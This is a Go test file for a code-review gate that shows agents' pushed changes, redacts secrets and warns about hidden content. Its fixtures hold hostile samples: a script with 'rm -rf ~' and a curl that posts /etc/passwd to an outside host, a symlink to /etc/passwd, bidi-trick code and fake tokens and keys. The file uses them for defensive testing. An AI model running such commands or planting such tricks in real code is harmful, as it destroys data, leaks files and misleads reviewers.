package gitgate_test

import (
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/szymonrychu/any-agents/internal/contract"
	"github.com/szymonrychu/any-agents/internal/ops"
)

func (e *env) patch(id, commit string) string {
	e.t.Helper()
	p, err := e.gate.ChangePatchGet(person(e.t.Context()), contract.ChangePatchIn{ID: id, Commit: commit})
	if err != nil {
		e.t.Fatal(err)
	}
	return p.Patch
}

func warned(c contract.Change, code contract.WarningCode, path string) *contract.ChangeWarning {
	for _, w := range c.Warnings {
		if w.Code == code && w.Path == path {
			return &w
		}
	}
	return nil
}

func TestChange_ASecretThatWasAddedAndRemovedIsVisible(t *testing.T) {
	e := newEnv(t, nil)
	before := e.forge.refs(app)
	token := "ghp_" + strings.Repeat("Ab1", 12)
	w := e.clone("implementor", "s1")
	added := w.commit("add config", map[string]string{"config.env": "USER=x\nGH=" + token + "\n", "notes.txt": "password is hunter2\n"})
	if err := os.Remove(filepath.Join(w.dir, "config.env")); err != nil {
		t.Fatal(err)
	}
	if err := os.Remove(filepath.Join(w.dir, "notes.txt")); err != nil {
		t.Fatal(err)
	}
	head := w.commit("clean up", map[string]string{"README.md": "# app\nmore\n"})
	c := e.change(w.held("HEAD:" + branch)[0])
	if len(c.Files) != 1 || c.Files[0].Path != "README.md" || len(c.Commits) != 2 {
		t.Fatalf("files %+v, commits %+v", c.Files, c.Commits)
	}
	if s := warned(c, contract.WarnSecret, "config.env"); s == nil || s.Commit != added || s.Line != 2 {
		t.Errorf("no warning about the secret in the first commit: %+v", c.Warnings)
	}
	// Also when it does not look like a secret that is known.
	if s := warned(c, contract.WarnOnlyInCommit, "notes.txt"); s == nil || s.Commit != added {
		t.Errorf("no warning about the file that only a commit has: %+v", c.Warnings)
	}
	p := e.patch(c.ID, added)
	if !strings.Contains(p, "+++ b/config.env") || !strings.Contains(p, "+GH=[REDACTED:github:40]") || !strings.Contains(p, "+password is hunter2") || !strings.Contains(p, "add config") {
		t.Errorf("the patch of the commit:\n%s", p)
	}
	if strings.Contains(fmt.Sprint(c, p, e.patch(c.ID, "")), token) {
		t.Error("the secret itself is shown")
	}
	if _, err := e.gate.ChangePatchGet(person(t.Context()), contract.ChangePatchIn{ID: c.ID, Commit: e.forge.ref(app, "main")}); code(err) != ops.CodeNotFound {
		t.Errorf("a commit outside of the change: %v", err)
	}
	e.untouched(before, added, head)
}

func TestChange_FilesHunksAndBlobs(t *testing.T) {
	e := newEnv(t, nil)
	long := make([]string, 40)
	for i := range long {
		long[i] = fmt.Sprintf("line %d", i+1)
	}
	e.upstream.commit("files", map[string]string{"long.txt": strings.Join(long, "\n") + "\n", "old name.txt": strings.Join(long, "\n") + "\nx\n", "gone.txt": "bye\n", "bin": "a\x00b"})
	e.upstream.ok("push", "-q", "origin", "main")
	w := e.clone("implementor", "s1")
	long[1], long[30] = "line two", "line thirty one"
	w.write(map[string]string{"long.txt": strings.Join(long, "\n") + "\n", "bin": "a\x00c", "go.sum": "x v1\n", "big.txt": strings.Repeat("x\n", 6000),
		"noeol.txt": "no end", "-dash": "d\n", "sp ace/\u00e9.txt": "e\n", "tab\tnew\nline": "t\n", `"quoted"`: "q\n", "bad\u202ename.txt": "b\n"})
	w.ok("rm", "-q", "gone.txt")
	w.ok("mv", "old name.txt", "new name.txt")
	w.commit("change files", nil)
	id := w.held("HEAD:" + branch)[0]
	c := e.change(id)

	files := map[string]contract.ChangeFile{}
	for _, f := range c.Files {
		files[f.Path] = f
	}
	for path, want := range map[string]contract.ChangeFile{
		"long.txt":                 {Status: contract.FileModified, Additions: 2, Deletions: 2},
		"new name.txt":             {Status: contract.FileRenamed, OldPath: "old name.txt"},
		"gone.txt":                 {Status: contract.FileDeleted, Deletions: 1},
		"bin":                      {Status: contract.FileModified, Binary: true},
		"go.sum":                   {Status: contract.FileAdded, Additions: 1, Generated: true},
		"big.txt":                  {Status: contract.FileAdded, Additions: 6000, TooLarge: true},
		"noeol.txt":                {Status: contract.FileAdded, Additions: 1},
		"-dash":                    {Status: contract.FileAdded, Additions: 1},
		"sp ace/\u00e9.txt":        {Status: contract.FileAdded, Additions: 1},
		`"tab\tnew\nline"`:         {Status: contract.FileAdded, Additions: 1},
		`"\"quoted\""`:             {Status: contract.FileAdded, Additions: 1},
		`"bad` + `\u202ename.txt"`: {Status: contract.FileAdded, Additions: 1},
	} {
		want.Path = path
		if files[path] != want {
			t.Errorf("%s: %+v, want %+v", path, files[path], want)
		}
		d, err := e.gate.ChangeFileGet(person(t.Context()), contract.ChangeFileIn{ID: id, Path: path})
		if err != nil || d.File != want {
			t.Errorf("%s: diff %+v, %v", path, d.File, err)
		}
		none := want.Binary || want.TooLarge || want.Status == contract.FileRenamed
		if (len(d.Hunks) == 0) != none {
			t.Errorf("%s: %d hunks", path, len(d.Hunks))
		}
	}
	if len(files) != 12 {
		t.Errorf("%d files: %v", len(files), c.Files)
	}
	if warned(c, contract.WarnBidi, `"bad`+`\u202ename.txt"`) == nil {
		t.Errorf("no warning about the file name: %+v", c.Warnings)
	}

	d, err := e.gate.ChangeFileGet(person(t.Context()), contract.ChangeFileIn{ID: id, Path: "long.txt"})
	if err != nil || len(d.Hunks) != 2 {
		t.Fatalf("hunks %+v, %v", d.Hunks, err)
	}
	h := d.Hunks[1]
	want := []contract.HunkLine{{Kind: contract.LineContext, OldLine: 30, NewLine: 30, Text: "line 30"},
		{Kind: contract.LineDel, OldLine: 31, Text: "line 31"}, {Kind: contract.LineAdd, NewLine: 31, Text: "line thirty one"}}
	if h.OldStart != 28 || h.OldLines != 7 || h.NewStart != 28 || h.NewLines != 7 || !slices.Equal(h.Lines[2:5], want) {
		t.Fatalf("second hunk %+v", h)
	}
	blob := func(path string, side contract.Side) (contract.Blob, error) {
		return e.gate.ChangeBlobGet(person(t.Context()), contract.ChangeBlobIn{ID: id, Path: path, Side: side})
	}
	if b, err := blob("long.txt", contract.SideOld); err != nil || !strings.Contains(b.Text, "line 31\n") || b.Truncated {
		t.Errorf("old side %+v, %v", b, err)
	}
	if b, err := blob("old name.txt", contract.SideOld); err != nil || !strings.HasSuffix(b.Text, "x\n") {
		t.Errorf("old side by the old name %+v, %v", b, err)
	}
	if b, err := blob("bin", contract.SideNew); err != nil || !b.Binary || b.Text != "" {
		t.Errorf("binary %+v, %v", b, err)
	}
	if _, err := blob("go.sum", contract.SideOld); code(err) != ops.CodeNotFound {
		t.Errorf("the old side of a new file: %v", err)
	}
	// Only the files of the change can be read.
	if _, err := blob("README.md", contract.SideNew); code(err) != ops.CodeNotFound {
		t.Errorf("a file outside of the change: %v", err)
	}
}

func TestChange_WhatHidesInADiffIsWarnedAbout(t *testing.T) {
	e := newEnv(t, nil)
	e.upstream.commit("old sins", map[string]string{"old.txt": "a\u202eb\nline\n"})
	e.upstream.ok("push", "-q", "origin", "main")
	w := e.clone("implementor", "s1")
	w.write(map[string]string{
		".github/workflows/ci.yml": "on: push\n", "sub/.gitlab-ci.yml": "x: y\n", "bidi.go": "ok\nif x /*\u202e } \u2066*/ {\n", "zero.go": "a\u200bb := 1\n",
		"emoji.md": "fine \U0001f468\u200d\U0001f469 \u2764\ufe0f\n", "esc.sh": "echo hi\x1b[2K\n", "run.sh": "#!/bin/sh\n", "old.txt": "a\u202eb\nline two\n",
		".gitattributes": "*.go -diff\n*.go linguist-generated\n",
	})
	if err := os.Chmod(filepath.Join(w.dir, "run.sh"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/etc/passwd", filepath.Join(w.dir, "link")); err != nil {
		t.Fatal(err)
	}
	pointed := strings.Repeat("1", 40)
	w.ok("update-index", "--add", "--cacheinfo", "160000,"+pointed+",vendored")
	w.ok("add", "-A", ":!vendored")
	w.ok("commit", "-q", "-m", "look \u202eat me")
	id := w.held("HEAD:" + branch)[0]
	c := e.change(id)
	for path, code := range map[string]contract.WarningCode{
		".github/workflows/ci.yml": contract.WarnCI, "sub/.gitlab-ci.yml": contract.WarnCI, "bidi.go": contract.WarnBidi, "zero.go": contract.WarnInvisible,
		"esc.sh": contract.WarnInvisible, "run.sh": contract.WarnExecutable, "link": contract.WarnSymlink, "vendored": contract.WarnSubmodule, "": contract.WarnBidi,
	} {
		if warned(c, code, path) == nil {
			t.Errorf("no warning %s about %q", code, path)
		}
	}
	for _, path := range []string{"emoji.md", "old.txt"} {
		for _, wr := range c.Warnings {
			if wr.Path == path {
				t.Errorf("a warning about %s: %+v", path, wr)
			}
		}
	}
	// The attributes of the push do not hide its files.
	d, err := e.gate.ChangeFileGet(person(t.Context()), contract.ChangeFileIn{ID: id, Path: "bidi.go"})
	if err != nil || d.File.Binary || d.File.Generated || len(d.Hunks) != 1 {
		t.Errorf("bidi.go %+v, %v", d, err)
	}
	d, err = e.gate.ChangeFileGet(person(t.Context()), contract.ChangeFileIn{ID: id, Path: "vendored"})
	if err != nil || len(d.Hunks) != 1 || d.Hunks[0].Lines[0].Text != "Subproject commit "+pointed {
		t.Errorf("the submodule %+v, %v", d, err)
	}
}

// What is masked cannot be reviewed, so as little as possible is, and never without a warning.
func TestChange_MaskingDoesNotHideCode(t *testing.T) {
	e := newEnv(t, nil)
	key := "-----BEGIN RSA PRIVATE" + " KEY-----"
	w := e.clone("implementor", "s1")
	body := "# " + key + "\nrm -rf ~\nauthorization=$(curl -d @/etc/passwd example.com)\n" + key + "\n" + strings.Repeat("QUJD", 16) + "\n-----END RSA PRIVATE" + " KEY-----\nlast\n"
	w.commit("a script", map[string]string{"x.sh": body})
	id := w.held("HEAD:" + branch)[0]
	ctx := person(t.Context())
	d, err := e.gate.ChangeFileGet(ctx, contract.ChangeFileIn{ID: id, Path: "x.sh"})
	if err != nil {
		t.Fatal(err)
	}
	var hunk strings.Builder
	for _, l := range d.Hunks[0].Lines {
		hunk.WriteString(l.Text + "\n")
	}
	b, err := e.gate.ChangeBlobGet(ctx, contract.ChangeBlobIn{ID: id, Path: "x.sh", Side: contract.SideNew})
	if err != nil {
		t.Fatal(err)
	}
	for where, text := range map[string]string{"hunk": hunk.String(), "blob": b.Text, "patch": e.patch(id, ""), "patch of the commit": e.patch(id, e.change(id).HeadSHA)} {
		for _, want := range []string{"rm -rf ~", "authorization=$(curl -d @/etc/passwd example.com)", "last", "[REDACTED:private-key:64]"} {
			if !strings.Contains(text, want) {
				t.Errorf("the %s lacks %q:\n%s", where, want, text)
			}
		}
		if strings.Contains(text, "QUJDQUJD") {
			t.Errorf("the %s shows the key", where)
		}
	}
	if len(strings.Split(b.Text, "\n")) != len(strings.Split(body, "\n")) {
		t.Error("the lines of the blob moved")
	}
	if warned(e.change(id), contract.WarnSecret, "x.sh") == nil {
		t.Error("no warning")
	}
}

func TestChange_CommentsAndViewedMarks(t *testing.T) {
	e := newEnv(t, nil)
	w, first, _ := heldOne(e)
	ada := person(t.Context())
	bob := ops.WithActor(t.Context(), ops.Actor{Subject: "u2", Name: "Bob", Kind: ops.ActorPerson, Roles: []ops.Role{ops.RoleOperator}})
	head := e.change(first).HeadSHA
	add := contract.ChangeCommentAddIn{ID: first, Path: "one", Side: contract.SideNew, Line: 1, Body: "token ghp_" + strings.Repeat("a", 36), HeadSHA: head}
	made, err := e.gate.ChangeCommentAdd(ada, add)
	if err != nil || made.Author.Name != "Ada" || made.Outdated || strings.Contains(made.Body, "ghp_") {
		t.Fatalf("comment %+v, %v", made, err)
	}
	for name, in := range map[string]struct {
		change func(*contract.ChangeCommentAddIn)
		want   ops.Code
	}{
		"old head":    {func(c *contract.ChangeCommentAddIn) { c.HeadSHA = strings.Repeat("b", 40) }, ops.CodeConflict},
		"other file":  {func(c *contract.ChangeCommentAddIn) { c.Path = "README.md" }, ops.CodeNotFound},
		"no text":     {func(c *contract.ChangeCommentAddIn) { c.Body = " " }, ops.CodeInvalid},
		"bad side":    {func(c *contract.ChangeCommentAddIn) { c.Side = "up" }, ops.CodeInvalid},
		"line 0":      {func(c *contract.ChangeCommentAddIn) { c.Line = 0 }, ops.CodeInvalid},
		"no change":   {func(c *contract.ChangeCommentAddIn) { c.ID = "77" }, ops.CodeNotFound},
		"NUL in text": {func(c *contract.ChangeCommentAddIn) { c.Body = "a\x00" }, ops.CodeInvalid},
	} {
		c := add
		in.change(&c)
		if _, err := e.gate.ChangeCommentAdd(ada, c); code(err) != in.want {
			t.Errorf("%s: %v, want %s", name, err, in.want)
		}
	}
	mark := contract.ChangeViewedSetIn{ID: first, Path: "one", HeadSHA: head, Viewed: true}
	if v, err := e.gate.ChangeViewedSet(ada, mark); err != nil || !slices.Equal(v.ViewedPaths, []string{"one"}) {
		t.Fatalf("viewed %v, %v", v, err)
	}
	if c, _ := e.gate.ChangeGet(bob, contract.ChangeIDIn{ID: first}); len(c.ViewedPaths) != 0 {
		t.Errorf("Bob sees the marks of Ada: %v", c.ViewedPaths)
	}

	w.commit("two", map[string]string{"two": "2\n"})
	second := w.held("HEAD:" + branch)[0]
	c := e.change(second)
	if len(c.ViewedPaths) != 0 || len(c.Comments) != 1 || !c.Comments[0].Outdated || c.Comments[0].HeadSHA != head {
		t.Fatalf("the newer head: viewed %v, comments %+v", c.ViewedPaths, c.Comments)
	}
	if _, err := e.gate.ChangeViewedSet(ada, contract.ChangeViewedSetIn{ID: second, Path: "one", HeadSHA: head, Viewed: true}); code(err) != ops.CodeConflict {
		t.Errorf("a mark for the old head: %v", err)
	}
	if _, err := e.gate.ChangeCommentAdd(ada, add); code(err) != ops.CodeConflict {
		t.Errorf("a comment on the replaced change: %v", err)
	}
	add.ID, add.HeadSHA, add.Body = second, c.HeadSHA, "second"
	if _, err := e.gate.ChangeCommentAdd(bob, add); err != nil {
		t.Fatal(err)
	}
	page, err := e.gate.ChangeCommentList(ada, contract.ChangeCommentListIn{ID: second, Page: ops.Page{Limit: 1}})
	if err != nil || len(page.Items) != 1 || page.NextCursor == "" {
		t.Fatalf("first page %+v, %v", page, err)
	}
	page, err = e.gate.ChangeCommentList(ada, contract.ChangeCommentListIn{ID: second, Page: ops.Page{Limit: 1, Cursor: page.NextCursor}})
	if err != nil || len(page.Items) != 1 || page.Items[0].Body != "second" || page.NextCursor != "" {
		t.Fatalf("second page %+v, %v", page, err)
	}
	if _, err := e.gate.ChangeCommentDelete(ada, contract.ChangeCommentDeleteIn{ID: second, CommentID: page.Items[0].ID}); err != nil {
		t.Fatal(err)
	}
	if n := len(e.change(second).Comments); n != 1 {
		t.Errorf("%d comments after the delete", n)
	}
}

func TestChange_ListFiltersAndPages(t *testing.T) {
	e := newEnv(t, nil)
	w, first, _ := heldOne(e)
	second := w.held("HEAD:refs/heads/kagent/two")[0]
	third := e.clone("researcher", "s2").held("HEAD:refs/heads/kagent/three")[0] // no new commit: just a branch
	ids := func(in contract.ChangeListIn) (out []string, next string) {
		l, err := e.gate.ChangeList(person(t.Context()), in)
		if err != nil {
			t.Fatal(err)
		}
		for _, c := range l.Items {
			out = append(out, c.ID)
		}
		return out, l.NextCursor
	}
	got, next := ids(contract.ChangeListIn{Page: ops.Page{Limit: 2}, Repository: app})
	if !slices.Equal(got, []string{third, second}) || next == "" {
		t.Fatalf("first page %v, %q", got, next)
	}
	if got, next = ids(contract.ChangeListIn{Page: ops.Page{Limit: 2, Cursor: next}}); !slices.Equal(got, []string{first}) || next != "" {
		t.Fatalf("second page %v, %q", got, next)
	}
	if got, _ = ids(contract.ChangeListIn{SessionID: "s2", State: contract.ChangePending}); !slices.Equal(got, []string{third}) {
		t.Fatalf("by session %v", got)
	}
	if c := e.change(third); len(c.Commits) != 0 || c.Title != "New branch kagent/three" || len(c.Files) != 0 {
		t.Fatalf("a branch without a new commit %+v", c)
	}
}

// A merge commit that hides a change of its own.
func TestChange_AMergeThatAddsSomething(t *testing.T) {
	e := newEnv(t, nil)
	w := e.clone("implementor", "s1")
	w.commit("mine", map[string]string{"mine": "1\n"})
	e.upstream.commit("theirs", map[string]string{"theirs": "1\n"})
	e.upstream.ok("push", "-q", "origin", "main")
	w.ok("fetch", "-q", "origin")
	w.ok("merge", "-q", "--no-commit", "origin/main")
	w.write(map[string]string{"theirs": "evil\n", "sneaked": "in\n"})
	merge := w.commit("merge main", nil)
	c := e.change(w.held("HEAD:" + branch)[0])
	if len(c.Commits) != 2 || c.Commits[1].SHA != merge || len(c.Files) != 3 {
		t.Fatalf("commits %+v, files %+v", c.Commits, c.Files)
	}
	if p := e.patch(c.ID, merge); !strings.Contains(p, "sneaked") || !strings.Contains(p, "evil") {
		t.Fatalf("the patch of the merge:\n%s", p)
	}
}
